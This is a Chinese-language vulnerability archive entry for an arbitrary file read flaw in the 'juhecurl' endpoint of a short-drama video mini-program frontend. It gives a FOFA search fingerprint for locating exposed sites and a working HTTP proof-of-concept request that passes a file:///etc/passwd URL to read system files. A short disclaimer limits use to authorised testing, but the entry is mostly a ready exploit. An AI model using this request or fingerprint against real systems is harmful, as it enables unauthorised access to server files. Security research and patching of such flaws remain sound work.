---
title: 短剧影视小程序前台juhecurl任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: 短剧影视小程序前台
published: '2024-09-02'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8119.html
biupoc_url: https://poc.biu.life/ti/9S10cDgcsnAsl3jLDlWor3qOmnut7PzWqw9DKmTnY3krb0qzyKOXuvE8TvNC9WqhXXWuRBs81GoK2njV6uR2fTSvm4f02abWOyfNWiJPCKkx1y28UH8
references: []
---

# 短剧影视小程序前台juhecurl任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9S10cDgcsnAsl3jLDlWor3qOmnut7PzWqw9DKmTnY3krb0qzyKOXuvE8TvNC9WqhXXWuRBs81GoK2njV6uR2fTSvm4f02abWOyfNWiJPCKkx1y28UH8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：短剧影视小程序前台
- **收录日期**：2024-09-02
- **PoC 状态**：Public

## 描述

短剧影视小程序是基于微信小程序平台开发的一套系统，该系统以短视频为主要形式，提供短篇幅、快节奏、高密度的影视内容，短剧影视小程序前台juhecurl任意文件读取漏洞，攻击者可利用此漏洞读取任意文件信息。

## PoC

```http
# 短剧影视小程序前台juhecurl任意文件读取漏洞







## fofa



```yaml

"/VwmRIfEYDH.php"

```



## poc



```javascript

GET /api/ems/juhecurl?url=file:///etc/passwd HTTP/1.1

Host: 127.0.0.1

Cache-Control: max-age=0

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.54 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```



![image-20240902102433044](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409021024146.png)



![image-20240902102440030](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409021024087.png)







## 漏洞来源



- https://mp.weixin.qq.com/s/3WYJzQnjl8hP7oXVZUEQuA
```

独立文件：[`pocs/2024/2024_短剧影视小程序前台juhecurl任意文件读取漏洞.http`](../../pocs/2024/2024_短剧影视小程序前台juhecurl任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8119.html
- 无
